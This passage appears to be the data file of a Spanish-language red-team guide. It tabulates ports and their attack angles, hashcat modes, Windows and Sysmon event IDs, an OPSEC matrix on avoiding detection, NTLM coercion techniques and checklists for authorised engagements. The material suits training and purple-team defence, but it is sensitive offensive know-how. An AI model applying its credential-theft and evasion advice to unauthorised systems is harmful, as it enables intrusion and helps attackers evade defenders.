    { port: "53 / TCP-UDP", service: "DNS", focus: "Zone Transfer (AXFR), registros SRV (_ldap._tcp, _kerberos._tcp), DNS tunneling/exfil." },
    { port: "80 / 443 / 8080", service: "HTTP(S)", focus: "VHosts, APIs (REST/GraphQL/Swagger), SSRF, IDOR, paneles admin, cabeceras, TLS/Certificados." },
    { port: "88 / TCP-UDP", service: "Kerberos", focus: "Enumeración de usuarios (Kerbrute), AS-REP Roasting, Kerberoasting, PKINIT (AD CS)." },
    { port: "111 / TCP-UDP", service: "RPCbind / Portmapper", focus: "Enumeración de servicios RPC (NFS, NIS), mapeo de puertos dinámicos en UNIX." },
    { port: "135 / TCP", service: "MSRPC", focus: "Endpoint Mapper, DCOM/WMI lateral, interfaces RPC de coerción (MS-EFSR/PetitPotam, MS-RPRN/PrinterBug, MS-DFSNM)." },
    { port: "139 / 445", service: "SMB", focus: "Null sessions, firma SMB (Signing off → Relay), SYSVOL/NETLOGON, shares escribibles, secretsdump." },
    { port: "161 / UDP", service: "SNMP", focus: "Community strings por defecto (public/private), enumeración de interfaces, procesos, usuarios y rutas (snmpwalk)." },
    { port: "389 / 636 / 3268", service: "LDAP / LDAPS / GC", focus: "Enumeración de AD (BloodHound, ACLs, LAPS, GPOs, Delegación), Channel Binding / LDAP Signing." },
    { port: "623 / UDP", service: "IPMI / BMC", focus: "Volcado de hashes IPMI 2.0 (RAKP), credenciales por defecto de iDRAC/iLO, acceso out-of-band al servidor." },
    { port: "1433 / TCP", service: "MSSQL", focus: "Auth mixta, SQL Links entre servidores, xp_cmdshell, UNC path coercion, rol de SCCM." },
    { port: "1521 / TCP", service: "Oracle TNS", focus: "Enumeración de SID, cuentas por defecto, TNS poisoning, lectura/escritura de ficheros." },
    { port: "2049 / TCP", service: "NFS", focus: "Exports montables (showmount -e), flag no_root_squash, secretos en volúmenes compartidos." },
    { port: "2375 / 2376", service: "Docker API", focus: "Socket/daemon Docker expuesto sin TLS: creación de contenedores privilegiados = escape a host trivial." },
    { port: "3306 / 5432", service: "MySQL / PostgreSQL", focus: "Credenciales por defecto, lectura de archivos, COPY FROM PROGRAM (Postgres), pivoteo a datos." },
    { port: "3389 / TCP", service: "RDP", focus: "NLA status, Restricted Admin Mode (PtH via xfreerdp), Session Hijacking, BlueKeep en legacy." },
    { port: "5985 / 5986", service: "WinRM", focus: "PowerShell Remoting, acceso interactivo con evil-winrm usando credenciales o NT hashes." },
    { port: "5900 / TCP", service: "VNC", focus: "Autenticación débil o nula, control gráfico remoto, contraseñas cortas (8 chars) auditables." },
    { port: "6379 / TCP", service: "Redis", focus: "Acceso sin autenticación, RCE vía module load / cron write, lectura de tokens de sesión en memoria." },
    { port: "6443 / 10250", service: "Kubernetes API / Kubelet", focus: "Acceso anónimo o con tokens robados, enumeración RBAC, ejecución en pods." },
    { port: "9200 / 9300", service: "Elasticsearch", focus: "Índices sin autenticación, exposición masiva de datos/logs, versiones con RCE." },
    { port: "9389 / TCP", service: "ADWS", focus: "Active Directory Web Services (SOAPHound / SharpHound sigiloso / módulo AD de PowerShell)." },
    { port: "11211 / TCP-UDP", service: "Memcached", focus: "Acceso sin auth, dump de claves en memoria, amplificación UDP." },
    { port: "27017 / TCP", service: "MongoDB", focus: "Instancias sin autenticación expuestas en subredes internas." }
  ],

  /* ------------------------------------------------------------------------
     MODOS HASHCAT
     ------------------------------------------------------------------------ */
  hashcatModes: [
    { mode: "1000", name: "NTLM", example: "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0", source: "SAM, NTDS.dit, LSASS, DCSync" },
    { mode: "1100", name: "Domain Cached Credentials (MSCacheV1)", example: "$DCC$...", source: "Equipos Windows legacy (pre-Vista)" },
    { mode: "5500", name: "NetNTLMv1 / NetNTLMv1+ESS", example: "user::DOMAIN:HHHH...:HHHH...:CCCCCCCCCCCCCCCC", source: "Responder con --lm/--disable-ess (crack a NT vía rainbow)" },
    { mode: "5600", name: "NetNTLMv2", example: "user::DOMAIN:1122334455667788:...", source: "Responder, coerción SMB/HTTP, relay fallido" },
    { mode: "13100", name: "Kerberos 5 TGS-REP etype 23 (RC4)", example: "$krb5tgs$23$*user$DOMAIN$spn*$...", source: "Kerberoasting (Rubeus / GetUserSPNs)" },
    { mode: "19600", name: "Kerberos 5 TGS-REP etype 17 (AES128)", example: "$krb5tgs$17$...", source: "Kerberoasting en cuentas con AES128" },
    { mode: "19700", name: "Kerberos 5 TGS-REP etype 18 (AES256)", example: "$krb5tgs$18$...", source: "Kerberoasting en cuentas con AES256 forzado" },
    { mode: "18200", name: "Kerberos 5 AS-REP etype 23 (RC4)", example: "$krb5asrep$23$user@DOMAIN:...", source: "AS-REP Roasting (PreAuth deshabilitada)" },
    { mode: "32100", name: "Kerberos 5 AS-REP etype 17 (AES128)", example: "$krb5asrep$17$...", source: "AS-REP Roasting (cuenta AES128)" },
    { mode: "32200", name: "Kerberos 5 AS-REP etype 18 (AES256)", example: "$krb5asrep$18$...", source: "AS-REP Roasting (cuenta AES256)" },
    { mode: "7500", name: "Kerberos 5 AS-REQ Pre-Auth etype 23 (RC4)", example: "$krb5pa$23$...", source: "Captura de tráfico Kerberos en red" },
    { mode: "19900", name: "Kerberos 5 AS-REQ Pre-Auth etype 18 (AES256)", example: "$krb5pa$18$...", source: "Captura de AS-REQ con cifrado AES" },
    { mode: "2100", name: "Domain Cached Credentials 2 (MSCacheV2)", example: "$DCC2$10240#user#...", source: "Registro SECURITY / secretsdump (LSA)" },
    { mode: "1800", name: "sha512crypt ($6$)", example: "$6$salt$hash...", source: "Linux /etc/shadow" },
    { mode: "500", name: "md5crypt ($1$)", example: "$1$salt$hash...", source: "Linux legacy, dispositivos de red (Cisco)" },
    { mode: "3200", name: "bcrypt ($2a$, $2b$, $2y$)", example: "$2b$12$...", source: "Aplicaciones web modernas / PostgreSQL" },
    { mode: "22000", name: "WPA-PBKDF2-PMKID+EAPOL", example: "WPA*02*...", source: "Auditoría Wi-Fi (hcxdumptool)" },
    { mode: "13400", name: "KeePass 1/2 (KDBX)", example: "$keepass$*2*...", source: "Bases de datos KeePass descubiertas en shares" },
    { mode: "16500", name: "JWT (JSON Web Token HS256/384/512)", example: "eyJ...hdr.eyJ...payload.sig", source: "Tokens de sesión web con secreto HMAC débil" },
    { mode: "18300", name: "Apple DPAPI / Keychain · 28100 Win Hello/DPAPI", example: "Variable según contexto", source: "Extracción local de almacenes protegidos" }
  ],

  /* ------------------------------------------------------------------------
     EVENT IDS & SYSMON (TELEMETRÍA / HUELLA OPSEC)
     ------------------------------------------------------------------------ */
  eventIds: [
    { id: "4624", source: "Windows Security", desc: "Logon exitoso. Observa Logon Type: 2 (Local), 3 (Network/SMB/WMI), 8 (NetworkCleartext), 9 (NewCredentials / runas /netonly), 10 (RDP)." },
    { id: "4625", source: "Windows Security", desc: "Logon fallido. Alto volumen = Password Spraying o Brute Force (NTLM). Kerberos genera 4771 en su lugar." },
    { id: "4648", source: "Windows Security", desc: "Logon con credenciales explícitas (runas, overpass, movimiento lateral programático)." },
    { id: "4662", source: "Windows Security (DC)", desc: "Operación en objeto de directorio. Con GUID DS-Replication-Get-Changes(-All) indica DCSync." },
    { id: "4672", source: "Windows Security", desc: "Privilegios especiales asignados a nuevo logon (SeDebugPrivilege, SeImpersonatePrivilege)." },
    { id: "4688", source: "Windows Security", desc: "Creación de proceso (con Command Line Auditing muestra argumentos completos). Clave para fork-and-run." },
    { id: "4697 / 7045", source: "Security / System", desc: "Instalación de nuevo servicio. Firma clásica de PsExec, smbexec o persistencia por servicio." },
    { id: "4698 / 4702", source: "Windows Security", desc: "Creación/modificación de Tarea Programada (atexec, persistencia)." },
    { id: "4720 / 4726", source: "Windows Security", desc: "Creación / eliminación de cuenta de usuario. Delata cuentas de prueba sin cleanup." },
    { id: "4728 / 4732 / 4756", source: "Windows Security", desc: "Adición de miembro a grupo global / local / universal privilegiado (Domain Admins, Enterprise Admins)." },
    { id: "4768 / 4771", source: "Windows Security (DC)", desc: "Solicitud de TGT (AS-REQ) / Pre-Auth fallida. Detecta Kerbrute, AS-REP Roasting y Password Spraying Kerberos." },
    { id: "4769", source: "Windows Security (DC)", desc: "Solicitud de Ticket de Servicio (TGS). Encryption Type 0x17 (RC4) masivo indica Kerberoasting." },
    { id: "4886 / 4887", source: "Windows Security (CA)", desc: "AD CS: solicitud / emisión de certificado. SAN arbitrario (ESC1) o emisión a UPN de admin es señal de abuso." },
    { id: "5140 / 5145", source: "Windows Security", desc: "Acceso a recurso compartido de red (ADMIN$, C$, IPC$, SYSVOL). Típico de movimiento lateral SMB." },
    { id: "1102 / 104", source: "Security / System", desc: "Registro de auditoría borrado. Borrar logs es un IoC de altísima fidelidad: evítalo, no lo hagas." },
    { id: "Sysmon ID 1", source: "Sysmon", desc: "Process Creation con hashes, ParentProcessId y línea de comandos (detecta relaciones padre-hijo anómalas)." },
    { id: "Sysmon ID 3", source: "Sysmon", desc: "Network Connection. Correlaciona qué proceso (rundll32.exe, notepad.exe) realiza conexiones externas (beaconing)." },
    { id: "Sysmon ID 7", source: "Sysmon", desc: "Image Loaded. Detecta DLLs no firmadas o carga inusual de clr.dll/amsi.dll en procesos no-.NET." },
    { id: "Sysmon ID 8", source: "Sysmon", desc: "CreateRemoteThread. Indicador primario de inyección entre procesos." },
    { id: "Sysmon ID 10", source: "Sysmon", desc: "ProcessAccess. Acceso con PROCESS_VM_READ a lsass.exe = volcado de credenciales." },
    { id: "Sysmon ID 11 / 23", source: "Sysmon", desc: "FileCreate / FileDelete. Detecta drop de herramientas en disco y borrado de artefactos." },
    { id: "Sysmon ID 22", source: "Sysmon", desc: "DNSEvent. Registra qué proceso resolvió cada dominio C2 (correlación de beaconing DNS)." },
    { id: "PS 4104", source: "PowerShell Operational", desc: "Script Block Logging. Registra el código PowerShell desofuscado justo antes de ejecutarse." }
  ],

  /* ------------------------------------------------------------------------
     OPSEC — MATRIZ DE PRESUPUESTO DE RUIDO (NOISE BUDGET)
     El eje de toda la guía: cada acción tiene un coste de telemetría.
     ------------------------------------------------------------------------ */
  opsecMatrix: [
    { action: "Volcado de LSASS (handle directo)", noise: "Muy Alto", telemetry: "Sysmon ID 10 (ProcessAccess a lsass.exe), EDR en modo kernel", opsec: "Evítalo. Usa DCSync, DPAPI remoto o Kerberoast offline. Si es imprescindible, usa nanodump/técnicas con menor huella y un solo intento." },
    { action: "DCSync (replicación DRS)", noise: "Medio", telemetry: "Event ID 4662 con GUID DS-Replication-Get-Changes", opsec: "Lánzalo desde una IP/cuenta coherente con un DC o cuenta de servicio legítima; nunca desde una workstation de usuario." },
    { action: "Kerberoasting masivo (todos los SPN)", noise: "Alto", telemetry: "Ráfaga de Event ID 4769 con etype 0x17 (RC4)", opsec: "Solicita TGS de forma selectiva (/user:svc_x), no en bloque. El cracking es offline y de ruido cero." },
    { action: "SharpHound -c All en entorno con MDI", noise: "Alto", telemetry: "Consultas LDAP masivas, NetSessionEnum, SAMR", opsec: "Fracciona (-c Group,ACL,Trusts primero), evita métodos de sesión, respeta jitter entre recolecciones." },
    { action: "Password Spraying", noise: "Alto si rápido", telemetry: "Event ID 4625 / 4771 en volumen, bloqueos de cuenta", opsec: "Calcula el umbral de bloqueo ANTES; 1 intento por cuenta por ventana, low-and-slow, respeta el reloj de reseteo." },
    { action: "Apagar/parchear EDR, ETW o AMSI", noise: "Muy Alto", telemetry: "Alertas de tampering, 4104, pérdida de heartbeat del agente", opsec: "Es un IoC de alta fidelidad. Preferible NO generar el evento que suprimirlo. Solo si el escenario lo exige y el White Team lo sabe." },
    { action: "Borrar logs de eventos", noise: "Muy Alto", telemetry: "Event ID 1102 / 104 (log cleared)", opsec: "Nunca borres logs: es más detectable que la acción que ocultas. El cleanup se hace quitando artefactos, no limpiando evidencia." },
    { action: "Beacon C2 con sleep bajo / sin jitter", noise: "Medio-Alto", telemetry: "Análisis de periodicidad y entropía (NDR), JA3/JA4", opsec: "Sleep alto + jitter ≥30-40%. Alinea el perfil Malleable con el tráfico legítimo del entorno." },
    { action: "Ejecución in-process / BOF", noise: "Bajo", telemetry: "Mínima (sin Sysmon ID 1 de proceso hijo)", opsec: "Patrón preferente: evita fork-and-run. Carga capacidades en memoria dentro del proceso del agente." },
    { action: "Abuso de certificados (AD CS / Shadow Creds)", noise: "Bajo", telemetry: "4886/4887 en la CA si está auditada; LDAP write en KeyCredentialLink", opsec: "Ruta de identidad muy limpia: no toca LSASS ni memoria. Sobrevive a rotación de contraseña. Documenta el certificado emitido para revocarlo en cleanup." }
  ],

  /* ------------------------------------------------------------------------
     COERCIÓN DE AUTENTICACIÓN (forzar NTLM/Kerberos de cuentas de máquina)
     ------------------------------------------------------------------------ */
  coercion: [
    { name: "PetitPotam", proto: "MS-EFSR (EfsRpcOpenFileRaw y otros)", trigger: "RPC sobre \\pipe\\lsarpc / efsrpc (445/135)", use: "Fuerza al DC/host a autenticar a tu listener. Combínalo con relay a AD CS (ESC8) para TGT de máquina." },
    { name: "PrinterBug (SpoolSample)", proto: "MS-RPRN (RpcRemoteFindFirstPrinterChangeNotification)", trigger: "Spooler Service activo (445/135)", use: "Coerción clásica vía servicio de impresión. Relay a LDAP (RBCD) o a AD CS. Muchos DCs aún tienen Spooler on." },
    { name: "DFSCoerce", proto: "MS-DFSNM (NetrDfsAddStdRoot)", trigger: "Servicio DFS en el DC (siempre presente)", use: "Alternativa cuando PetitPotam está parcheado: el servicio DFS no se puede deshabilitar fácilmente en un DC." },
    { name: "ShadowCoerce", proto: "MS-FSRVP (VSS)", trigger: "File Server VSS Agent Service", use: "Coerción vía snapshots de volumen. Menos común; útil cuando otras vías están mitigadas." },
    { name: "Coercer (automatizado)", proto: "Multi-protocolo", trigger: "Prueba MS-EFSR/RPRN/DFSNM/FSRVP en bloque", use: "Enumera y dispara todos los métodos de coerción conocidos contra un objetivo. Ruidoso: úsalo de forma dirigida." }
  ],

  /* ------------------------------------------------------------------------
     CHECKLISTS OPERATIVOS
     ------------------------------------------------------------------------ */
  checklists: [
    {
      group: "Pre-Operación & OPSEC",
      items: [
        { id: "pre-1", text: "Rules of Engagement (RoE), alcance (IPs/dominios/exclusiones) y Crown Jewels firmados por White Team." },
        { id: "pre-2", text: "Protocolo de Deconfliction, canales cifrados fuera de banda y Kill Switch acordados y probados." },
        { id: "pre-3", text: "Dominios envejecidos y categorizados correctamente; registros SPF/DKIM/DMARC configurados si aplica." },
        { id: "pre-4", text: "Infraestructura separada por función (Phishing vs C2 Interactivo vs Exfiltración) con Redirectors Nginx/CDN." },
        { id: "pre-5", text: "Firewall del Team Server restringido únicamente a IPs de Redirectors y VPN de gestión de operadores." },
        { id: "pre-6", text: "Perfil C2 (Malleable/HTTP) con Sleep/Jitter alto, User-Agent legítimo y huella TLS (JA3/JA4) coherente." },
        { id: "pre-7", text: "Presupuesto de ruido (noise budget) acordado por fase; artefactos validados contra un clon del EDR objetivo." },
        { id: "pre-8", text: "Seguro de responsabilidad, autorización legal firmada y datos de contacto 24/7 del White Team en mano." }
      ]
    },
    {
      group: "Reconocimiento & Acceso Inicial",
      items: [
        { id: "rec-1", text: "Enumeración pasiva completa: ASN, WHOIS, Certificate Transparency (crt.sh), Subfinder, Shodan/Censys." },
        { id: "rec-2", text: "Búsqueda de credenciales filtradas y secretos en repos públicos (TruffleHog/Gitleaks) y metadata en documentos (ExifTool)." },
        { id: "rec-3", text: "Identificación de portales SSO/IdP (Entra ID, Okta, ADFS), VPNs y política de bloqueo de cuentas antes de cualquier spray." },
        { id: "rec-4", text: "Validación de artefactos de acceso inicial contra entorno de pruebas replicando el EDR/AV objetivo." },
        { id: "rec-5", text: "Recon activo desde IPs desechables, NUNCA desde la infraestructura C2 o de phishing." }
      ]
    },
    {
      group: "Active Directory & Identidad",
      items: [
        { id: "ad-1", text: "Recolección de grafo con BloodHound / SharpHound (fraccionada y sin métodos ruidosos si el SOC monitoriza MDI)." },
        { id: "ad-2", text: "Auditoría de cuentas con SPN (Kerberoasting selectivo) y sin pre-autenticación Kerberos (AS-REP Roasting)." },
        { id: "ad-3", text: "Revisión de AD CS (certipy find -vulnerable) para plantillas ESC1–ESC16 y HTTP Web Enrollment (ESC8)." },
        { id: "ad-4", text: "Comprobación de Delegación (Unconstrained, Constrained S4U, RBCD), Shadow Credentials y MachineAccountQuota." },
        { id: "ad-5", text: "Auditoría de GPOs, SYSVOL, LAPS, gMSA, SMB/LDAP Signing y ACLs (WriteDACL/GenericAll/ForceChangePassword)." },
        { id: "ad-6", text: "Enumeración de SCCM/MECM (cuentas NAA, relay del MP) y rutas de coerción (PetitPotam/DFSCoerce)." }
      ]
    },
    {
      group: "Linux, Cloud & Cierre / Purple Team",
      items: [
        { id: "cl-1", text: "En Linux: revisar sudo -l, binarios SUID, Capabilities (getcap), cron/systemd escribibles (pspy) y sockets Docker/K8s." },
        { id: "cl-2", text: "En Cloud/Entra: enumerar roles IAM, metadatos IMDSv1/v2, Storage/S3, Service Principals, PRT y Conditional Access." },
        { id: "cl-3", text: "Registro cronológico exacto (UTC) de todas las acciones, hosts tocados, artefactos subidos y cuentas creadas." },
        { id: "cl-4", text: "Cleanup completo validado con White Team: implantes, tareas, cuentas, certificados emitidos y Shadow Credentials revertidos." },
        { id: "cl-5", text: "Sesión de Purple Team con mapeo ATT&CK Navigator, reglas Sigma/Sysmon y métricas MTTD/MTTC por técnica." }
      ]
    }
  ]
};
